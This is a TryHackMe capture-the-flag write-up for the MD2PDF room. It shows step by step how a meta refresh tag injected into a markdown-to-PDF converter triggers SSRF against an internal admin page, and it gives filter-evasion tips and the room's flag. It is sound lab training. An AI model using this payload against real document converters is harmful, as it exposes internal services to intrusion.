# MD2PDF — TryHackMe Writeup

**Challenge:** MD2PDF  
**Category:** Web  
**Difficulty:** Easy  
**Platform:** TryHackMe  
**Room:** [tryhackme.com/room/md2pdf](https://tryhackme.com/room/md2pdf)  
**Target OS:** Linux (Ubuntu)  
**Writeup by:** zham

**Flags:**
- Flag: `flag{1f4a2b6ffeaf4707c43885d704eaee4b}`

---

## Description

"TopTierConversions LTD is proud to announce its latest product: MD2PDF. This easy-to-use utility converts markdown files to PDF and is totally secure! Right...?"

A web challenge where the markdown-to-PDF converter is vulnerable to SSRF (Server-Side Request Forgery). The goal is to access an internal admin page that is only reachable from localhost.

---

## Prerequisites

- Kali Linux
- TryHackMe VPN connected
- Tools: `nmap`, `curl`, `pdftotext`

---

## Background Knowledge (Read This First!)

### What is SSRF?

SSRF (Server-Side Request Forgery) is a vulnerability where you trick a server into making HTTP requests on your behalf. Instead of the request coming from your machine, it comes from the server itself. This matters because servers often have access to internal services that are blocked from the outside — for example, an admin panel that only allows connections from `localhost`.

If you can control what URL the server fetches, you can point it at internal services and read the response.

### What is wkhtmltopdf?

wkhtmltopdf is a tool that converts HTML to PDF. It works by actually rendering the HTML like a browser would — following redirects, loading external resources, and executing certain HTML instructions. This makes it dangerous when it processes user-supplied input, because you can embed HTML tags that instruct it to load internal URLs.

### What is a Meta Refresh Redirect?

A `<meta>` refresh tag is an HTML instruction that tells a browser (or renderer) to navigate to a new URL after a specified delay:

```html
<meta http-equiv="refresh" content="0;url=http://example.com">
```

`content="0"` means redirect immediately. When wkhtmltopdf processes this tag, it follows the redirect just like a browser would — and since it runs on the server, the redirect goes out from `localhost`, bypassing any external restrictions.

---

## Step 1: Scan the Target

I start by running nmap to see what ports are open:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ nmap -sV 10.48.186.34
```

**Result:**
```
22/tcp   open  ssh     OpenSSH 8.2p1
80/tcp   open  http    MD2PDF web app
5000/tcp open  http    MD2PDF internal app
```

I find three open ports. Port 80 is the public-facing converter. Port 5000 is an internal instance of the same app. Port 22 is SSH. The fact that port 5000 is there but presumably restricted is already interesting.

---

## Step 2: Explore the Web App

I check what the main app looks like:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl http://10.48.186.34
```

It returns a page with a textarea and a Convert to PDF button. I test that it actually works:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl -s -X POST http://10.48.186.34/convert \
  --form-string 'md=# Hello World' \
  -o test.pdf

┌──(zham㉿kali)-[/media/sf_downloads]
└─$ pdftotext test.pdf -
Hello World
```

The converter is working. It takes markdown, converts it to a PDF, and sends it back.

---

## Step 3: Check the Internal Admin Page

I try accessing port 5000 directly:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl http://10.48.186.34:5000/admin
```

**Result:**
```html
<h1>Forbidden</h1>
<p>This page can only be seen internally (localhost:5000)</p>
```

The admin page exists but returns 403 Forbidden when accessed from outside. It only allows access from `localhost:5000`. This is the target.

---

## Step 4: Exploit SSRF via Meta Refresh

I look at the PDF structure to confirm wkhtmltopdf is being used — it leaves a `__WKANCHOR` marker in the binary. Since wkhtmltopdf follows HTML redirects, I can embed a `<meta>` refresh tag in the markdown input that points to the internal admin page. When the server renders it, the redirect comes from localhost — which is allowed.

I create the payload:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ curl -s -X POST http://10.48.186.34/convert \
  --form-string 'md=<meta http-equiv="refresh" content="0;url=http://127.0.0.1:5000/admin">' \
  -o flag.pdf
```

Then I extract the text from the resulting PDF:

```
┌──(zham㉿kali)-[/media/sf_downloads]
└─$ pdftotext flag.pdf -
flag{1f4a2b6ffeaf4707c43885d704eaee4b}
```

The flag is in the PDF. The `<meta>` refresh told wkhtmltopdf to redirect to `127.0.0.1:5000/admin`. Since wkhtmltopdf runs on the server, the request originates from localhost, bypasses the 403 restriction, and renders the full admin page content into the PDF.

---

## Mistakes Made

### Used -F instead of --form-string
My first attempt used `-F 'md=<meta ...'` instead of `--form-string`. The `-F` flag in curl interprets `<` as "read from file", so it tried to open a file called `meta ...` and failed with `curl: (26) Failed to open/read local data from file`. Switching to `--form-string` sends the value as literal text and the request worked immediately.

### Tried iframe and script tags first
I tried `<iframe src="http://127.0.0.1:5000/admin">` and a `<script>` XMLHttpRequest payload before landing on the `<meta>` redirect. Both returned `400 Bad Request` — the app filters those tags. The `<meta>` tag was not filtered and worked cleanly.

### Tried a markdown link
I also tried `[click](http://127.0.0.1:5000/admin)` thinking it might trigger wkhtmltopdf to fetch the URL. It only created a hyperlink in the PDF — it did not make wkhtmltopdf fetch and render the page. The `<meta>` refresh is what actually causes it to load and embed the content.

---

## All Flags Summary

| Flag | Location | Value |
|------|----------|-------|
| Flag | Internal admin page at `localhost:5000/admin` | `flag{1f4a2b6ffeaf4707c43885d704eaee4b}` |

---

## Attack Chain Summary

```
nmap → port 80 (public) + port 5000 (internal admin) + port 22
   |
curl /convert → markdown-to-PDF converter (wkhtmltopdf)
   |
curl port 5000/admin → 403 Forbidden (localhost only)
   |
<meta> refresh tag in md input → wkhtmltopdf redirects to 127.0.0.1:5000/admin
   |
pdftotext → flag{1f4a2b6ffeaf4707c43885d704eaee4b}
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service detection |
| `curl` | Send HTTP requests and download PDF |
| `pdftotext` | Extract text content from PDF |

---

## Key Takeaways

1. **Always scan all ports** — port 5000 was the internal service that held the flag and would have been missed with a default nmap scan
2. **wkhtmltopdf follows HTML redirects** — the `<meta>` refresh tag forces it to fetch and render internal URLs as if it were a browser
3. **Meta refresh bypasses tag filters** — when `<script>` and `<iframe>` are blocked, `<meta http-equiv="refresh">` is often missed by input filters
4. **Use --form-string in curl** — when form values contain `<` characters, `-F` interprets them as file reads; `--form-string` sends them as literal text
5. **403 does not mean unreachable** — a page restricted to localhost can still be accessed if you can make the server fetch it for you via SSRF
